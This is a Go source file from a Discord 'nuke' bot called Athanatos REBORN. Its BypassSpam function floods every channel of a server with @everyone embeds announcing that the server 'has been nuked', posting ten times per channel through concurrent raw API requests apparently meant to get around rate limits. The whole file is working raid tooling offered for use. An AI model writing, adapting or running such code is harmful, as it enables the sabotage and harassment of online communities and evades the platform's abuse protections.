package bypass

import (
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"
	"os"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func BypassSpam(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	godotenv.Load()

	EMBED_DESCRIPTION := os.Getenv("EMBED_DESCRIPTION")
	EMBED_TITLE := os.Getenv("EMBED_TITLE")
	EMBED_IMG_URL := os.Getenv("EMBED_IMG_URL")

	EMBED_DESCRIPTION = utils.TruncString(EMBED_DESCRIPTION, 4096)
	EMBED_TITLE = utils.TruncString(EMBED_TITLE, 256)

	if EMBED_DESCRIPTION == "" {
		EMBED_DESCRIPTION = "```This server was unfortunately nuked by Athanatos REBORN, a modified version of the [original Athanatos bot](https://github.com/n7tr/Athanatos-Discord-Bot) made by Blood Group.\nYou can find the modified source code [here](https://github.com/at48/athanatos-reborn).```"
	}
	if EMBED_TITLE == "" {
		EMBED_TITLE = "**This server has been nuked by Athanatos REBORN**"
	}
	if EMBED_IMG_URL == "" {
		EMBED_IMG_URL = "https://github.com/at48/athanatos-REBORN/blob/main/src/athanatos-REBORN.png?raw=true"
	}

	guild, err := s.State.Guild(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild: ", err)
		return
	}

	thumbnail := discordgo.MessageEmbedThumbnail{
		URL: EMBED_IMG_URL,
	}

	embed := discordgo.MessageEmbed{
		Title:       EMBED_TITLE,
		Description: EMBED_DESCRIPTION + "\n\n" + "> **Bot joined at: ** " + "`" + fmt.Sprint(guild.JoinedAt) + "`\n\n",
		Color:       16777215,
		Thumbnail:   &thumbnail,
	}

	dataMsg := discordgo.MessageSend{
		Content: "@everyone",
		Embeds:  []*discordgo.MessageEmbed{&embed},
	}

	jsonData, _ := json.Marshal(dataMsg)

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		fmt.Println("Error: ", err)
	}

	smoothed := requests.Smooth(channels)

	for _, ch := range smoothed {
		wg := new(sync.WaitGroup)
		wg.Add(len(ch))
		for _, channel := range ch {
			go func(ch *discordgo.Channel) {
				defer wg.Done()
				for i := 0; i < 10; i++ {
					wg.Add(1)
					go func() {
						defer wg.Done()
						requests.Sendhttp("https://discord.com/api/v9/channels/"+ch.ID+"/messages", "POST", jsonData)
					}()
					time.Sleep(time.Second)
				}
			}(channel)
		}
		wg.Wait()
		time.Sleep(time.Second)
	}
}
